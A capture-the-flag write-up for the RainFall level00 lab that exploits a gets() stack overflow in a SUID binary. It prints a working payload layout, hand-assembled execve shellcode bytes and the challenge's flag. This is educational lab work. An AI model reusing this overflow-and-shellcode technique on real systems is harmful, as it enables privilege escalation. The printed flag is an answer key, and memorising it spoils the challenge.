# RainFall level00 — `case`

- **Goal**: Exploit the SUID binary `/home/level00/case` (SUID flag00, uid 1017) to read `/home/flag00/.pass`.
- **Flag**: `czugaihitjx0lys47blkh0qwtzz1c9g6`
- **Vulnerability**: `gets()` in `auth_loop` — stack buffer overflow with no bounds check (CWE-242).
- **Technique**: hijack RIP with shellcode placed on the stack → `execve("/bin/cat", flag)`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Return address can be overwritten directly |
| NX | None (RWE stack) | Shellcode on the stack is executable |
| ASLR | Disabled (`=0`) | Stack address is fixed |
| SUID | Owned by flag00 | euid=flag00 → can read the flag |

---

## 2. Vulnerability & Offset

`auth_loop()` has a simple frame: only `char credentials[64]` + `int sid`.
`gets([rbp-0x50])` reads input with no length check and overruns the stack.

```
[rbp-0x50] credentials[64] + padding = 76
[rbp-0x04] int sid                   =  4   (80 = 0x50 so far)
[rbp]      Saved RBP                 =  8   (88 so far)
[rbp+0x08] Return Address (RIP)      =  8   <- target
```

**→ Offset to the return address = 88.**

> Fill the padding so it **does not match** the correct answer, routing `verify_credentials` down the FAIL (else) branch.
> (The success branch dereferences `sid`, already corrupted by the overflow, and crashes before `ret`.)

---

## 3. Exploit

```python
# Constraint: gets() stops at newline, so no 0x0a in shellcode/address.
#             (0x00 is harmless — gets does not stop on NUL.)
payload = b"\x90"*88 + struct.pack("<Q", ret) + b"\x90"*512 + SC + b"\n"
#          └ padding(88) ┘   └ return addr ┘   └ NOP sled ┘  └shellcode┘
```

- Point the return address at the NOP sled laid down afterward → wherever we land in the sled, we slide to the shellcode.
- **Address resolution**: run the child with `env={}` (empty environment) to fix the stack layout →
  scan downward over a narrow range (top-0x100 ~ -0x3000) from the end of `[stack]` in `/proc/self/maps`.

**Shellcode** `execve("/bin/cat", ["/bin/cat","/home/flag00/.pass"], NULL)` (NUL-free):

```nasm
eb 15        jmp  +0x15
5f           pop  rdi              ; rdi = &"/bin/cat"
48 8d 77 09  lea  rsi, [rdi+9]     ; rsi = &"/home/flag00/.pass"
48 31 c0     xor  rax, rax
50 56 57     push NULL; push rsi; push rdi   ; argv
48 89 e6     mov  rsi, rsp
48 31 d2     xor  rdx, rdx         ; envp = NULL
b0 3b 0f 05  mov al,0x3b; syscall  ; execve
e8 e6ffffff  call -0x1a
"/bin/cat\0/home/flag00/.pass\0"
```

> Why `cat`: `execve` keeps euid=flag00 and `cat` does not drop privileges, so no `setreuid` needed.
> `cat` prints its argument file and exits, so there is no shell-input (EOF) problem.

---

## 4. Likely Q&A

- **Vulnerability?** → `gets` stack BOF in `auth_loop` (offset 88).
- **Why the FAIL branch?** → The success branch crashes on the corrupted `sid`; FAIL reaches `ret` cleanly.
- **Why cat?** → We only need to read the flag; euid is kept, so no `setreuid`/shell input required.
- **0x00 in the address?** → `gets` only stops on newline, not NUL, so it is harmless.

## References
- `gets(3)` (CWE-242): https://man7.org/linux/man-pages/man3/gets.3.html
- CWE-121 Stack BOF: https://cwe.mitre.org/data/definitions/121.html
